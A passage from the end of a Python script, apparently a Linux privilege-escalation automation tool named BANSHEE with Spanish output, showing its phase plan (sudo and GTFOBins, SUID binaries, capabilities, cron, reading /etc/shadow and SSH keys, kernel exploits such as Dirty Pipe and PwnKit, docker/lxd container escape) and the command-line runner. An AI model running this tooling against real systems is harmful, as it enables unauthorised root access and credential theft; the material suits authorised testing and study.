        ("02", "sudo",                    "sudo -l → NOPASSWD + GTFOBins + LD_PRELOAD"),
        ("03", "SUID / SGID",             "find / -perm -4000 → binarios peligrosos conocidos"),
        ("04", "Capabilities",            "getcap -r / → cap_setuid, cap_sys_admin, etc."),
        ("05", "Cron jobs",               "/etc/crontab + cron.d + scripts escribibles"),
        ("06", "Archivos sensibles",      "/etc/passwd+shadow, claves SSH, configs con passwords"),
        ("07", "Kernel exploits",         "uname -r → Dirty Pipe, Dirty COW, PwnKit, etc."),
        ("08", "Servicios internos",      "ss -tlnp → puertos locales (MySQL, Redis, MongoDB...)"),
        ("09", "Docker / LXD",            "grupo docker/lxd/disk → container escape"),
        ("10", "Resumen",                 "Todos los vectores ordenados por severidad"),
    ]

    for num, title, desc in phases:
        print(f"\n  {C.VIOLET}{C.BOLD}FASE {num}{C.RESET}  ·  {title}")
        print(f"  {C.DIM}┌─ QUÉ HACE ─────────────────────────────────────────────┐{C.RESET}")
        print(f"  {C.DIM}│{C.RESET}  {C.WHITE}{desc}{C.RESET}")
        print(f"  {C.DIM}└────────────────────────────────────────────────────────┘{C.RESET}")

    print(f"\n{C.VIOLET}{C.BOLD}{line}{C.RESET}\n")

# ─────────────────────────────────────────────────────────────────
# MAIN
# ─────────────────────────────────────────────────────────────────
def main():
    banner()

    parser = argparse.ArgumentParser(
        description="BANSHEE — Linux Privilege Escalation Automation · DonTrebor1 (Hacksparr0w)",
        formatter_class=argparse.RawTextHelpFormatter
    )
    parser.add_argument("--auto",    action="store_true",
                        help="Ejecutar todas las fases automáticamente")
    parser.add_argument("--plan",    action="store_true",
                        help="Mostrar plan de privesc sin ejecutar nada")
    parser.add_argument("--resume",  help="Reanudar desde fichero de estado")
    parser.add_argument("-o", "--output", help="Carpeta de output (default: banshee_output)",
                        default="banshee_output")

    args = parser.parse_args()

    if args.plan:
        run_plan_mode()
        return

    if args.resume:
        ctx   = BansheeContext.load(args.resume)
        chain = BansheeChain(ctx)
        chain.phase_summary()
        return

    output_dir = Path(args.output)
    output_dir.mkdir(exist_ok=True)
    ok(f"Output → {output_dir.resolve()}")

    ctx = BansheeContext(output_dir=str(output_dir))
    chain = BansheeChain(ctx)

    if args.auto:
        chain.phase_sysinfo()
        chain.phase_sudo()
        chain.phase_suid()
        chain.phase_capabilities()
        chain.phase_cron()
        chain.phase_files()
        chain.phase_kernel()
        chain.phase_services()
        chain.phase_containers()
        chain.phase_summary()
    else:
        warn("Sin --auto ni --plan.")
        info("Uso: python3 banshee.py --auto")
        info("Plan: python3 banshee.py --plan")

if __name__ == "__main__":
    main()
